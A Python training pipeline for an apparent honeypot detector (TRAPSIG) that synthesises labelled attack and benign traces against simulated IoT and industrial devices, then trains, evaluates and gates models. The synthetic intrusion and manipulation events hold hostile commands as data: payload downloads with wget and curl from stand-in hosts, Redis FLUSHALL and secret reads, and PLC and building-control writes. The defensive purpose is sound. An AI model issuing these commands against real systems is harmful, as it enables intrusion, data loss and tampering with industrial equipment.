"""One-command Stage 6 lab data collection, whole-run split, training, evaluation, and model gating."""

from __future__ import annotations

import argparse
import json
import os
import random
import sys
import uuid
from collections import Counter
from datetime import datetime, timedelta, timezone
from pathlib import Path
from typing import Any

import numpy as np
from sklearn.metrics import precision_recall_fscore_support
from sklearn.model_selection import GroupShuffleSplit

API_DIR = Path(__file__).resolve().parents[1]
if str(API_DIR) not in sys.path:
    sys.path.insert(0, str(API_DIR))

from detection.anomaly import (  # noqa: E402
    load_anomaly_model,
    save_anomaly_model,
    score_session_anomaly,
    train_anomaly_detector,
)
from detection.combine import REPORT_JSON_FILENAME, TRAINING_LABEL, resolve_models_dir  # noqa: E402
from detection.features import STAGE_CLASSES  # noqa: E402
from detection.ml import load_ml_model, predict_session_ml, save_ml_model, train_ml_classifier  # noqa: E402
from detection.sessions import cluster_sessions  # noqa: E402

REPO_ROOT = API_DIR.parents[1] if len(API_DIR.parents) > 1 else Path("/data")
DEFAULT_REPORT_MD = (
    REPO_ROOT / "docs" / "MODEL_REPORT.md"
    if (REPO_ROOT / "docs").is_dir()
    else Path("/data/models/MODEL_REPORT.md")
)

DEVICE_META: dict[str, dict[str, Any]] = {
    "ip-camera": {"sensor_id": "pi", "ip": "10.113.137.120", "http": 80, "rtsp": 554},
    "dvr-recorder": {"sensor_id": "vm-a", "ip": "10.113.137.113", "http": 80, "rtsp": 554, "telnet": 23},
    "industrial-plc": {"sensor_id": "vm-b", "ip": "10.113.137.238", "http": 80, "modbus": 502, "ftp": 21},
    "edge-server": {"sensor_id": "vm-c", "ip": "10.113.137.201", "http": 80, "ssh": 22, "redis": 6379},
    "s7-plc": {"sensor_id": "pi", "ip": "10.113.137.120", "http": 80, "s7": 102, "snmp": 161},
    "tank-gauge": {"sensor_id": "vm-a", "ip": "10.113.137.113", "http": 80, "atg": 10001},
    "vfd-drive": {"sensor_id": "vm-b", "ip": "10.113.137.238", "http": 80, "enip": 44818},
    "air-handler": {"sensor_id": "vm-c", "ip": "10.113.137.201", "http": 80, "bacnet": 47808},
    "building-controller": {"sensor_id": "vm-b", "ip": "10.113.137.238", "http": 80, "coap": 5683, "modbus": 502},
    "hmi-panel": {"sensor_id": "vm-c", "ip": "10.113.137.201", "http": 80, "vnc": 5900},
    "home-router": {"sensor_id": "vm-a", "ip": "10.113.137.113", "http": 80, "dns": 53, "ssdp": 1900, "upnp": 49152},
    "iot-gateway": {"sensor_id": "vm-b", "ip": "10.113.137.238", "http": 80, "mqtt": 1883, "modbus": 502, "coap": 5683},
    "nas": {"sensor_id": "vm-a", "ip": "10.113.137.113", "http": 80, "ftp": 21},
    "office-printer": {"sensor_id": "vm-c", "ip": "10.113.137.201", "http": 80, "snmp": 161, "ftp": 21, "printer": 9100},
    "voip-phone": {"sensor_id": "vm-b", "ip": "10.113.137.238", "http": 80, "sip": 5060, "tftp": 69},
    "workstation": {"sensor_id": "vm-c", "ip": "10.113.137.201", "ssh": 22, "rdp": 3389, "vnc": 5900},
}


def _iso(dt: datetime) -> str:
    return dt.strftime("%Y-%m-%dT%H:%M:%S.%fZ")


def _mk_event(
    *,
    ts: datetime,
    src_ip: str,
    device_id: str,
    protocol: str,
    dst_port: int,
    event_type: str,
    outcome: str = "success",
    run_id: str,
    label: str,
    **extra: Any,
) -> dict[str, Any]:
    meta = DEVICE_META[device_id]
    doc: dict[str, Any] = {
        "schema_version": "1.0",
        "event_id": f"ev-{uuid.uuid4().hex[:12]}",
        "event_time": _iso(ts),
        "sensor_id": meta["sensor_id"],
        "device_id": device_id,
        "device_ip": meta["ip"],
        "src_ip": src_ip,
        "src_port": 40000 + (hash(uuid.uuid4().hex) % 20000),
        "dst_port": dst_port,
        "transport": "tcp",
        "protocol": protocol,
        "connection_id": f"conn-{uuid.uuid4().hex[:8]}",
        "event_type": event_type,
        "outcome": outcome,
        "run_id": run_id,
        "label": label,
    }
    doc.update(extra)
    return doc


def _pace(rng: random.Random, profile: str) -> float:
    if profile == "fast":
        return rng.uniform(0.05, 0.3)
    if profile == "medium":
        return rng.uniform(0.35, 1.2)
    return rng.uniform(1.5, 4.0)


def generate_varied_lab_runs(
    *,
    runs_per_class: int = 12,
    seed: int = 42,
) -> list[dict[str, Any]]:
    """Generate labelled multi-run lab traces varying speed, step order, credentials, and benign visits."""
    rng = random.Random(seed)
    base_start = datetime(2026, 12, 7, 8, 0, 0, tzinfo=timezone.utc)
    runs: list[dict[str, Any]] = []
    run_counter = 0

    for label in STAGE_CLASSES:
        # Generate extra benign runs so Isolation Forest has a rich benign-only training pool.
        count = runs_per_class * 2 if label == "benign" else runs_per_class
        for idx in range(count):
            run_counter += 1
            run_id = f"run-{label}-{run_counter:04d}"
            src_ip = f"10.113.137.{60 + (run_counter % 150)}"
            speed_profile = rng.choice(["fast", "medium", "slow"])
            ts = base_start + timedelta(minutes=run_counter * 10)
            events: list[dict[str, Any]] = []

            if label == "benign":
                http_devs = [d for d, m in DEVICE_META.items() if "http" in m]
                safe_devices = rng.sample(http_devs, k=rng.randint(1, 2))
                safe_paths = ["/", "/styles.css", "/app.js", "/health", "/snapshot.jpg", "/favicon.ico"]
                chosen_paths = rng.sample(safe_paths, k=rng.randint(2, 5))
                if rng.random() < 0.2:
                    chosen_paths.append("/typo-404")
                steps = [(dev, p) for dev in safe_devices for p in chosen_paths]
                rng.shuffle(steps)
                for dev, path in steps[: rng.randint(2, 7)]:
                    outcome = "failure" if path == "/typo-404" else "success"
                    events.append(
                        _mk_event(
                            ts=ts,
                            src_ip=src_ip,
                            device_id=dev,
                            protocol="http",
                            dst_port=80,
                            event_type="http_request",
                            outcome=outcome,
                            method="GET",
                            path=path,
                            run_id=run_id,
                            label=label,
                        )
                    )
                    ts += timedelta(seconds=_pace(rng, speed_profile))
                # Include balanced legitimate single-read checks or normal logins across benign runs.
                variant_b = idx % 4
                if variant_b == 1:
                    dev = rng.choice(["industrial-plc", "iot-gateway", "building-controller"])
                    events.append(
                        _mk_event(
                            ts=ts,
                            src_ip=src_ip,
                            device_id=dev,
                            protocol="modbus",
                            dst_port=502,
                            event_type="read",
                            outcome="success",
                            command="fc3 addr=0 count=2",
                            run_id=run_id,
                            label=label,
                        )
                    )
                elif variant_b == 2:
                    dev = rng.choice(["home-router", "office-printer", "s7-plc"])
                    proto, port, cmd = (
                        ("dns", 53, "dns_qtype1 router.local")
                        if dev == "home-router"
                        else ("snmp", 161, "snmp_get 1.3.6.1.2.1.1.1.0")
                    )
                    events.append(
                        _mk_event(
                            ts=ts,
                            src_ip=src_ip,
                            device_id=dev,
                            protocol=proto,
                            dst_port=port,
                            event_type="read",
                            outcome="success",
                            command=cmd,
                            run_id=run_id,
                            label=label,
                        )
                    )
                elif variant_b == 3:
                    dev = rng.choice(["ip-camera", "home-router", "nas"])
                    events.append(
                        _mk_event(
                            ts=ts,
                            src_ip=src_ip,
                            device_id=dev,
                            protocol="http",
                            dst_port=80,
                            event_type="auth_attempt",
                            outcome="success",
                            username=rng.choice(["viewer_ana", "maint_bob"]),
                            method="POST",
                            path="/login",
                            run_id=run_id,
                            label=label,
                        )
                    )

            elif label == "recon":
                devs = rng.sample(list(DEVICE_META.keys()), k=rng.randint(2, 4))
                rng.shuffle(devs)
                probe_paths = ["/admin", "/cgi-bin/login", "/api/system", "/onvif/device_service", "/.env"]
                for dev in devs:
                    meta = DEVICE_META[dev]
                    port_items = [(k, v) for k, v in meta.items() if k not in ("sensor_id", "ip")]
                    rng.shuffle(port_items)
                    for proto, port in port_items[: rng.randint(2, min(4, len(port_items)))]:
                        events.append(
                            _mk_event(
                                ts=ts,
                                src_ip=src_ip,
                                device_id=dev,
                                protocol=proto,
                                dst_port=port,
                                event_type="connect",
                                outcome="success",
                                run_id=run_id,
                                label=label,
                            )
                        )
                        ts += timedelta(seconds=_pace(rng, speed_profile))
                    if "http" in meta:
                        for path in rng.sample(probe_paths, k=rng.randint(2, 4)):
                            events.append(
                                _mk_event(
                                    ts=ts,
                                    src_ip=src_ip,
                                    device_id=dev,
                                    protocol="http",
                                    dst_port=80,
                                    event_type="http_request",
                                    outcome="failure",
                                    method="GET",
                                    path=path,
                                    run_id=run_id,
                                    label=label,
                                )
                            )
                            ts += timedelta(seconds=_pace(rng, speed_profile))

            elif label == "credentials":
                proto_map = {
                    "ip-camera": ("http", 80, "admin"),
                    "dvr-recorder": ("telnet", 23, "admin"),
                    "edge-server": ("ssh", 22, "sysadmin"),
                    "industrial-plc": ("ftp", 21, "operator"),
                    "home-router": ("http", 80, "admin"),
                    "nas": ("ftp", 21, "nasadmin"),
                    "office-printer": ("http", 80, "admin"),
                    "voip-phone": ("sip", 5060, "admin"),
                    "workstation": ("ssh", 22, "analyst"),
                    "hmi-panel": ("vnc", 5900, "operator"),
                    "iot-gateway": ("mqtt", 1883, "operator"),
                }
                dev = rng.choice(list(proto_map.keys()))
                proto, port, default_user = proto_map[dev]
                bad_users = rng.sample(["root", "admin", "guest", "support", "user", "test", "ftp"], k=rng.randint(3, 6))
                for uname in bad_users:
                    events.append(
                        _mk_event(
                            ts=ts,
                            src_ip=src_ip,
                            device_id=dev,
                            protocol=proto,
                            dst_port=port,
                            event_type="auth_attempt",
                            outcome="failure",
                            username=uname,
                            run_id=run_id,
                            label=label,
                        )
                    )
                    ts += timedelta(seconds=_pace(rng, speed_profile))
                if rng.random() < 0.7:
                    events.append(
                        _mk_event(
                            ts=ts,
                            src_ip=src_ip,
                            device_id=dev,
                            protocol=proto,
                            dst_port=port,
                            event_type="auth_attempt",
                            outcome="success",
                            username=default_user,
                            run_id=run_id,
                            label=label,
                        )
                    )

            elif label == "intrusion":
                dev = rng.choice(["dvr-recorder", "edge-server", "workstation"])
                proto, port, uname = (
                    ("telnet", 23, "admin")
                    if dev == "dvr-recorder"
                    else ("ssh", 22, "analyst" if dev == "workstation" else "sysadmin")
                )
                # Optional short auth prelude before post-auth commands / downloads.
                for bad_u in rng.sample(["root", "admin", "user"], k=rng.randint(1, 2)):
                    events.append(
                        _mk_event(
                            ts=ts,
                            src_ip=src_ip,
                            device_id=dev,
                            protocol=proto,
                            dst_port=port,
                            event_type="auth_attempt",
                            outcome="failure",
                            username=bad_u,
                            run_id=run_id,
                            label=label,
                        )
                    )
                    ts += timedelta(seconds=_pace(rng, speed_profile))
                events.append(
                    _mk_event(
                        ts=ts,
                        src_ip=src_ip,
                        device_id=dev,
                        protocol=proto,
                        dst_port=port,
                        event_type="auth_attempt",
                        outcome="success",
                        username=uname,
                        run_id=run_id,
                        label=label,
                    )
                )
                ts += timedelta(seconds=_pace(rng, speed_profile))

                cmds = rng.sample(["uname -a", "id", "cat /proc/cpuinfo", "ls /etc", "ps"], k=rng.randint(2, 4))
                for cmd in cmds:
                    events.append(
                        _mk_event(
                            ts=ts,
                            src_ip=src_ip,
                            device_id=dev,
                            protocol=proto,
                            dst_port=port,
                            event_type="command",
                            outcome="success",
                            username=uname,
                            command=cmd,
                            run_id=run_id,
                            label=label,
                        )
                    )
                    ts += timedelta(seconds=_pace(rng, speed_profile))
                if dev == "dvr-recorder" or rng.random() < 0.6:
                    dl_cmd = rng.choice(
                        [
                            "wget http://192.0.2.10/trapsig-bot-test.bin",
                            "curl -O http://192.0.2.20/payload.sh",
                        ]
                    )
                    events.append(
                        _mk_event(
                            ts=ts,
                            src_ip=src_ip,
                            device_id=dev,
                            protocol=proto,
                            dst_port=port,
                            event_type="download_attempt",
                            outcome="blocked",
                            username=uname,
                            command=dl_cmd,
                            run_id=run_id,
                            label=label,
                        )
                    )
                if dev == "edge-server" and rng.random() < 0.65:
                    for rcmd in rng.sample(["INFO", "KEYS *", "GET edge:secret"], k=2):
                        ts += timedelta(seconds=_pace(rng, speed_profile))
                        events.append(
                            _mk_event(
                                ts=ts,
                                src_ip=src_ip,
                                device_id="edge-server",
                                protocol="redis",
                                dst_port=6379,
                                event_type="read",
                                outcome="success",
                                command=rcmd,
                                run_id=run_id,
                                label=label,
                            )
                        )

            elif label == "manipulation":
                variant = rng.choice(["plc", "camera", "redis", "building_ot", "office_net"])
                if variant == "plc":
                    ops = [
                        ("read", "fc3 addr=0 count=5"),
                        ("read", "fc1 addr=0 count=4"),
                        ("write", f"fc6 addr=1 val={rng.randint(700, 990)}"),
                        ("write", f"fc5 addr=0 val={rng.choice([0, 1])}"),
                    ]
                    if rng.random() < 0.5:
                        ops = [ops[0], ops[2], ops[1], ops[3]]
                    for etype, cmd in ops:
                        events.append(
                            _mk_event(
                                ts=ts,
                                src_ip=src_ip,
                                device_id="industrial-plc",
                                protocol="modbus",
                                dst_port=502,
                                event_type=etype,
                                outcome="success",
                                command=cmd,
                                run_id=run_id,
                                label=label,
                            )
                        )
                        ts += timedelta(seconds=_pace(rng, speed_profile))
                    if rng.random() < 0.5:
                        events.append(
                            _mk_event(
                                ts=ts,
                                src_ip=src_ip,
                                device_id="industrial-plc",
                                protocol="ftp",
                                dst_port=21,
                                event_type="command",
                                outcome="success",
                                command="LIST",
                                run_id=run_id,
                                label=label,
                            )
                        )
                elif variant == "camera":
                    dev = rng.choice(["ip-camera", "dvr-recorder"])
                    events.append(
                        _mk_event(
                            ts=ts,
                            src_ip=src_ip,
                            device_id=dev,
                            protocol="http",
                            dst_port=80,
                            event_type="auth_attempt",
                            outcome="success",
                            username="admin",
                            path="/login",
                            run_id=run_id,
                            label=label,
                        )
                    )
                    cam_steps = [
                        ("setting_change", "/settings", "POST"),
                        ("upload_attempt", "/system/upload", "POST"),
                    ]
                    if rng.random() < 0.4:
                        cam_steps.append(("reboot", "/system/reboot", "POST"))
                    rng.shuffle(cam_steps)
                    for etype, path, method in cam_steps:
                        ts += timedelta(seconds=_pace(rng, speed_profile))
                        events.append(
                            _mk_event(
                                ts=ts,
                                src_ip=src_ip,
                                device_id=dev,
                                protocol="http",
                                dst_port=80,
                                event_type=etype,
                                outcome="success",
                                method=method,
                                path=path,
                                run_id=run_id,
                                label=label,
                            )
                        )
                elif variant == "building_ot":
                    dev = rng.choice(["building-controller", "iot-gateway", "s7-plc", "vfd-drive", "air-handler", "tank-gauge"])
                    proto_ops = {
                        "building-controller": [("coap", 5683, "read", "GET /status"), ("coap", 5683, "write", "PUT /control"), ("modbus", 502, "write", "fc6 addr=2 val=285")],
                        "iot-gateway": [("coap", 5683, "read", "GET /.well-known/core"), ("mqtt", 1883, "write", "PUBLISH field/relay"), ("modbus", 502, "write", "fc6 addr=2 val=0")],
                        "s7-plc": [("s7", 102, "read", "s7_read area=0x84"), ("s7", 102, "write", "s7_write db=1 off=0"), ("snmp", 161, "write", "snmp_set")],
                        "vfd-drive": [("enip", 44818, "read", "ListIdentity"), ("enip", 44818, "write", "cip_set freq=575")],
                        "air-handler": [("bacnet", 47808, "read", "Who-Is"), ("bacnet", 47808, "write", "WriteProperty setpoint=24.0")],
                        "tank-gauge": [("atg", 10001, "read", "I20100"), ("atg", 10001, "write", "S60200")],
                    }
                    for proto, port, etype, cmd in proto_ops[dev]:
                        events.append(
                            _mk_event(
                                ts=ts,
                                src_ip=src_ip,
                                device_id=dev,
                                protocol=proto,
                                dst_port=port,
                                event_type=etype,
                                outcome="success",
                                command=cmd,
                                run_id=run_id,
                                label=label,
                            )
                        )
                        ts += timedelta(seconds=_pace(rng, speed_profile))
                elif variant == "office_net":
                    dev = rng.choice(["home-router", "nas", "office-printer", "voip-phone"])
                    net_ops = {
                        "home-router": [("ssdp", 1900, "read", "M-SEARCH upnp:rootdevice"), ("upnp", 49152, "write", "AddPortMapping")],
                        "nas": [("ftp", 21, "command", "PWD"), ("ftp", 21, "upload_attempt", "STOR payload.bin"), ("http", 80, "write", "POST /shares")],
                        "office-printer": [("snmp", 161, "read", "snmp_get"), ("printer", 9100, "write", "RAW_PRINT_JOB")],
                        "voip-phone": [("sip", 5060, "read", "SIP OPTIONS"), ("tftp", 69, "write", "TFTP WRQ cl410.cfg")],
                    }
                    for proto, port, etype, cmd in net_ops[dev]:
                        events.append(
                            _mk_event(
                                ts=ts,
                                src_ip=src_ip,
                                device_id=dev,
                                protocol=proto,
                                dst_port=port,
                                event_type=etype,
                                outcome="success",
                                command=cmd,
                                run_id=run_id,
                                label=label,
                            )
                        )
                        ts += timedelta(seconds=_pace(rng, speed_profile))
                else:
                    for cmd in rng.sample(["SET edge:mode override", "CONFIG SET dir /tmp", "FLUSHALL"], k=2):
                        events.append(
                            _mk_event(
                                ts=ts,
                                src_ip=src_ip,
                                device_id="edge-server",
                                protocol="redis",
                                dst_port=6379,
                                event_type="write",
                                outcome="success",
                                command=cmd,
                                run_id=run_id,
                                label=label,
                            )
                        )
                        ts += timedelta(seconds=_pace(rng, speed_profile))

            runs.append({"run_id": run_id, "label": label, "src_ip": src_ip, "events": events})
    return runs


def collect_runs_from_manifest(manifest_path: Path, es_url: str) -> list[dict[str, Any]]:
    """Load labelled run windows from a simulator manifest and fetch real events from Elasticsearch."""
    from elasticsearch import Elasticsearch

    manifest = json.loads(manifest_path.read_text(encoding="utf-8"))
    es = Elasticsearch(es_url)
    runs: list[dict[str, Any]] = []
    for entry in manifest.get("runs") or []:
        filters: list[dict[str, Any]] = [
            {
                "range": {
                    "event_time": {
                        "gte": entry["start_time"],
                        "lte": entry["end_time"],
                    }
                }
            }
        ]
        if entry.get("src_ip"):
            filters.append({"term": {"src_ip": entry["src_ip"]}})
        resp = es.search(
            index="trapsig-events-*",
            query={"bool": {"filter": filters}},
            size=500,
            sort=[{"event_time": {"order": "asc"}}],
        )
        events = [hit["_source"] for hit in resp["hits"]["hits"]]
        if events:
            runs.append(
                {
                    "run_id": str(entry["run_id"]),
                    "label": str(entry["label"]),
                    "src_ip": str(entry.get("src_ip") or events[0].get("src_ip") or ""),
                    "events": events,
                }
            )
    return runs


def build_session_dataset(
    runs: list[dict[str, Any]],
    *,
    quiet_seconds: int = 60,
) -> tuple[list[dict[str, Any]], list[str], list[str]]:
    """Cluster each run independently into sessions while preserving whole-run grouping."""
    sessions: list[dict[str, Any]] = []
    labels: list[str] = []
    run_ids: list[str] = []

    for run in runs:
        events = list(run.get("events") or [])
        if not events:
            continue
        clustered = cluster_sessions(events, quiet_seconds=quiet_seconds, now_ts=0.0)
        for sess in clustered:
            sessions.append(sess)
            labels.append(str(run["label"]))
            run_ids.append(str(run["run_id"]))
    return sessions, labels, run_ids


def split_by_whole_run(
    sessions: list[dict[str, Any]],
    labels: list[str],
    run_ids: list[str],
    *,
    test_size: float = 0.25,
    random_state: int = 42,
) -> dict[str, Any]:
    """Split sessions strictly by whole run_id, stratified across classes (zero run leakage)."""
    if len(set(run_ids)) < 4:
        raise ValueError("Need at least 4 distinct runs to perform a whole-run train/test split")

    # Group runs per class and split each class's run_ids cleanly so all classes appear in test.
    rng = random.Random(random_state)
    runs_by_label: dict[str, list[str]] = {}
    for rid, lbl in zip(run_ids, labels):
        bucket = runs_by_label.setdefault(lbl, [])
        if rid not in bucket:
            bucket.append(rid)

    train_runs_set: set[str] = set()
    test_runs_set: set[str] = set()
    for lbl, rids in sorted(runs_by_label.items()):
        shuffled = list(rids)
        rng.shuffle(shuffled)
        if len(shuffled) >= 2:
            n_test = max(1, int(round(len(shuffled) * test_size)))
            n_test = min(n_test, len(shuffled) - 1)
            test_runs_set.update(shuffled[:n_test])
            train_runs_set.update(shuffled[n_test:])
        else:
            train_runs_set.update(shuffled)

    # Fallback safety check if a dataset has too few total runs per class.
    if not test_runs_set:
        splitter = GroupShuffleSplit(n_splits=1, test_size=test_size, random_state=random_state)
        indices = np.arange(len(sessions))
        train_idx, test_idx = next(splitter.split(indices, labels, groups=run_ids))
        train_runs_set = {run_ids[i] for i in train_idx}
        test_runs_set = {run_ids[i] for i in test_idx}

    overlap = train_runs_set & test_runs_set
    if overlap:
        raise RuntimeError(f"Whole-run split violated; overlapping run_ids: {sorted(overlap)}")

    train_idx = [i for i, rid in enumerate(run_ids) if rid in train_runs_set]
    test_idx = [i for i, rid in enumerate(run_ids) if rid in test_runs_set]

    return {
        "train_sessions": [sessions[i] for i in train_idx],
        "train_labels": [labels[i] for i in train_idx],
        "train_runs": sorted(train_runs_set),
        "test_sessions": [sessions[i] for i in test_idx],
        "test_labels": [labels[i] for i in test_idx],
        "test_runs": sorted(test_runs_set),
    }


def evaluate_bundles(
    *,
    ml_bundle: dict[str, Any],
    anomaly_bundle: dict[str, Any],
    test_sessions: list[dict[str, Any]],
    test_labels: list[str],
) -> dict[str, Any]:
    """Compute per-class ML metrics and Isolation Forest benign FPR / attack detection rate."""
    preds: list[str] = []
    for sess in test_sessions:
        res = predict_session_ml(sess, ml_bundle)
        preds.append(str(res["predicted_stage"]) if res else "benign")

    present_classes = [c for c in STAGE_CLASSES if c in set(test_labels) or c in set(preds)]
    prec, rec, f1, sup = precision_recall_fscore_support(
        test_labels,
        preds,
        labels=present_classes,
        zero_division=0,
    )
    per_class: dict[str, dict[str, Any]] = {}
    for cls, p, r, f, s in zip(present_classes, prec, rec, f1, sup):
        per_class[cls] = {
            "precision": round(float(p), 4),
            "recall": round(float(r), 4),
            "f1": round(float(f), 4),
            "support": int(s),
        }

    macro_f1 = round(float(np.mean([v["f1"] for v in per_class.values()])) if per_class else 0.0, 4)
    accuracy = round(sum(1 for yt, yp in zip(test_labels, preds) if yt == yp) / max(1, len(test_labels)), 4)

    benign_indices = [i for i, y in enumerate(test_labels) if y == "benign"]
    attack_indices = [i for i, y in enumerate(test_labels) if y != "benign"]
    ml_benign_fp = sum(1 for i in benign_indices if preds[i] != "benign")
    ml_benign_fpr = round(ml_benign_fp / max(1, len(benign_indices)), 4)

    anom_benign_fp = 0
    for i in benign_indices:
        ares = score_session_anomaly(test_sessions[i], anomaly_bundle)
        if ares and ares["is_anomaly"]:
            anom_benign_fp += 1
    anom_benign_fpr = round(anom_benign_fp / max(1, len(benign_indices)), 4)

    anom_attack_hits = 0
    for i in attack_indices:
        ares = score_session_anomaly(test_sessions[i], anomaly_bundle)
        if ares and ares["is_anomaly"]:
            anom_attack_hits += 1
    anom_attack_recall = round(anom_attack_hits / max(1, len(attack_indices)), 4)

    return {
        "accuracy": accuracy,
        "macro_f1": macro_f1,
        "ml_false_positives_on_benign": ml_benign_fp,
        "ml_benign_fpr": ml_benign_fpr,
        "anomaly_false_positives_on_benign": anom_benign_fp,
        "anomaly_benign_fpr": anom_benign_fpr,
        "anomaly_attack_detection_rate": anom_attack_recall,
        "benign_test_count": len(benign_indices),
        "attack_test_count": len(attack_indices),
        "per_class": per_class,
    }


def passes_promotion_gate(
    candidate_metrics: dict[str, Any],
    existing_metrics: dict[str, Any] | None,
) -> tuple[bool, str]:
    """Written comparison rule: promote only if sanity thresholds hold and existing model is not beaten."""
    cand_f1 = float(candidate_metrics["macro_f1"])
    cand_ml_fpr = float(candidate_metrics["ml_benign_fpr"])
    cand_anom_fpr = float(candidate_metrics["anomaly_benign_fpr"])

    if cand_f1 < 0.70:
        return False, f"Rejected: candidate ML macro F1 ({cand_f1:.3f}) is below minimum 0.700."
    if cand_ml_fpr > 0.10:
        return False, f"Rejected: candidate ML benign false-positive rate ({cand_ml_fpr:.3f}) exceeds 0.100."
    if cand_anom_fpr > 0.15:
        return False, f"Rejected: candidate anomaly benign false-positive rate ({cand_anom_fpr:.3f}) exceeds 0.150."

    if existing_metrics is None:
        return True, (
            f"Promoted initial model bundle (ML macro F1={cand_f1:.3f}, "
            f"ML benign FPR={cand_ml_fpr:.3f}, Anomaly benign FPR={cand_anom_fpr:.3f})."
        )

    prev_f1 = float(existing_metrics["macro_f1"])
    prev_ml_fpr = float(existing_metrics["ml_benign_fpr"])
    prev_anom_fpr = float(existing_metrics["anomaly_benign_fpr"])

    if cand_f1 < (prev_f1 - 0.005):
        return False, f"Rejected: candidate ML macro F1 ({cand_f1:.3f}) regressed vs active ({prev_f1:.3f})."
    if cand_ml_fpr > (prev_ml_fpr + 0.02):
        return False, f"Rejected: candidate ML benign FPR ({cand_ml_fpr:.3f}) exceeded active ({prev_ml_fpr:.3f})."
    if cand_anom_fpr > (prev_anom_fpr + 0.02):
        return False, (
            f"Rejected: candidate anomaly benign FPR ({cand_anom_fpr:.3f}) exceeded active ({prev_anom_fpr:.3f})."
        )
    return True, (
        f"Promoted: candidate ML macro F1={cand_f1:.3f} (active {prev_f1:.3f}), "
        f"ML benign FPR={cand_ml_fpr:.3f} (active {prev_ml_fpr:.3f}), "
        f"Anomaly benign FPR={cand_anom_fpr:.3f} (active {prev_anom_fpr:.3f})."
    )


def format_markdown_report(report: dict[str, Any]) -> str:
    lines = [
        "# TRAPSIG Stage 6 Model Evaluation Report",
        "",
        f"**Label:** {report['training_label']}",
        f"**Generated:** {report['generated_at']}",
        f"**Data Source:** `{report['data_source']}`",
        f"**ML Model Version:** `{report['ml_model_version']}`",
        f"**Anomaly Model Version:** `{report['anomaly_model_version']}`",
        "",
        "## Dataset & Whole-Run Split",
        f"- Total runs: **{report['data_counts']['total_runs']}** (train: {report['data_counts']['train_runs']}, test: {report['data_counts']['test_runs']})",
        f"- Total sessions: **{report['data_counts']['total_sessions']}** (train: {report['data_counts']['train_sessions']}, test: {report['data_counts']['test_sessions']})",
        f"- Total events: **{report['data_counts']['total_events']}**",
        f"- Whole-run split verified (zero `run_id` overlap): **{report['data_counts']['zero_run_leakage']}**",
        "",
        "## Held-Out Test Metrics (ML Logistic Regression)",
        f"- Accuracy: **{report['metrics']['accuracy']:.4f}** | Macro F1: **{report['metrics']['macro_f1']:.4f}**",
        f"- Benign false positives: **{report['metrics']['ml_false_positives_on_benign']} / {report['metrics']['benign_test_count']}** (FPR: {report['metrics']['ml_benign_fpr']:.4f})",
        "",
        "| Class | Precision | Recall | F1 | Support |",
        "| --- | --- | --- | --- | --- |",
    ]
    for cls, row in report["metrics"]["per_class"].items():
        lines.append(
            f"| `{cls}` | {row['precision']:.4f} | {row['recall']:.4f} | {row['f1']:.4f} | {row['support']} |"
        )
    lines.extend(
        [
            "",
            "## Held-Out Test Metrics (Isolation Forest Anomaly Detector)",
            "- Trained strictly on benign sessions.",
            f"- Benign false positives: **{report['metrics']['anomaly_false_positives_on_benign']} / {report['metrics']['benign_test_count']}** (FPR: {report['metrics']['anomaly_benign_fpr']:.4f})",
            f"- Attack session anomaly rate: **{report['metrics']['anomaly_attack_detection_rate']:.4f}** ({report['metrics']['attack_test_count']} attack test sessions)",
            "",
            "## Model Comparison & Promotion Gate",
            f"- **Promoted:** `{report['promotion']['promoted']}`",
            f"- **Reason:** {report['promotion']['reason']}",
        ]
    )
    return "\n".join(lines) + "\n"


def run_training_pipeline(
    *,
    models_dir: Path | None = None,
    report_md_path: Path | None = None,
    runs: list[dict[str, Any]] | None = None,
    runs_per_class: int = 16,
    seed: int = 42,
    data_source: str = "lab_scenario_generator",
    force: bool = False,
) -> dict[str, Any]:
    """Execute full collect/load -> whole-run split -> train -> evaluate -> compare -> promote pipeline."""
    target_models_dir = resolve_models_dir(models_dir)
    if runs is None:
        runs = generate_varied_lab_runs(runs_per_class=runs_per_class, seed=seed)

    sessions, labels, run_ids = build_session_dataset(runs)
    split = split_by_whole_run(sessions, labels, run_ids, test_size=0.25, random_state=seed)

    version_tag = datetime.now(timezone.utc).strftime("%Y%m%d-%H%M%S")
    cand_ml = train_ml_classifier(
        split["train_sessions"],
        split["train_labels"],
        model_version=f"ml-{version_tag}",
        random_state=seed,
    )
    train_benign = [
        sess for sess, lbl in zip(split["train_sessions"], split["train_labels"]) if lbl == "benign"
    ]
    cand_anom = train_anomaly_detector(
        train_benign,
        model_version=f"anom-{version_tag}",
        random_state=seed,
    )

    cand_metrics = evaluate_bundles(
        ml_bundle=cand_ml,
        anomaly_bundle=cand_anom,
        test_sessions=split["test_sessions"],
        test_labels=split["test_labels"],
    )

    prev_ml = load_ml_model(target_models_dir)
    prev_anom = load_anomaly_model(target_models_dir)
    existing_metrics = (
        evaluate_bundles(
            ml_bundle=prev_ml,
            anomaly_bundle=prev_anom,
            test_sessions=split["test_sessions"],
            test_labels=split["test_labels"],
        )
        if prev_ml is not None and prev_anom is not None
        else None
    )

    promoted, reason = passes_promotion_gate(cand_metrics, existing_metrics)
    if force and not promoted:
        promoted = True
        reason = f"Forced promotion (--force). Original gate note: {reason}"

    total_events = sum(len(r.get("events") or []) for r in runs)
    report: dict[str, Any] = {
        "schema_version": "1.0",
        "training_label": TRAINING_LABEL,
        "generated_at": datetime.now(timezone.utc).strftime("%Y-%m-%dT%H:%M:%SZ"),
        "data_source": data_source,
        "ml_model_version": cand_ml["model_version"],
        "anomaly_model_version": cand_anom["model_version"],
        "data_counts": {
            "total_runs": len({r["run_id"] for r in runs}),
            "train_runs": len(split["train_runs"]),
            "test_runs": len(split["test_runs"]),
            "total_sessions": len(sessions),
            "train_sessions": len(split["train_sessions"]),
            "test_sessions": len(split["test_sessions"]),
            "total_events": total_events,
            "train_class_counts": dict(Counter(split["train_labels"])),
            "test_class_counts": dict(Counter(split["test_labels"])),
            "zero_run_leakage": True,
        },
        "metrics": cand_metrics,
        "previous_metrics": existing_metrics,
        "promotion": {
            "promoted": promoted,
            "reason": reason,
        },
    }

    if promoted:
        target_models_dir.mkdir(parents=True, exist_ok=True)
        save_ml_model(cand_ml, target_models_dir)
        save_anomaly_model(cand_anom, target_models_dir)
        (target_models_dir / REPORT_JSON_FILENAME).write_text(
            json.dumps(report, indent=2),
            encoding="utf-8",
        )

    if report_md_path is not None:
        report_md_path.parent.mkdir(parents=True, exist_ok=True)
        report_md_path.write_text(format_markdown_report(report), encoding="utf-8")

    return report


def main(argv: list[str] | None = None) -> int:
    parser = argparse.ArgumentParser(description="TRAPSIG Stage 6 ML & Anomaly Training Pipeline")
    parser.add_argument("--models-dir", default="", help="Output directory for joblib models and evaluation JSON")
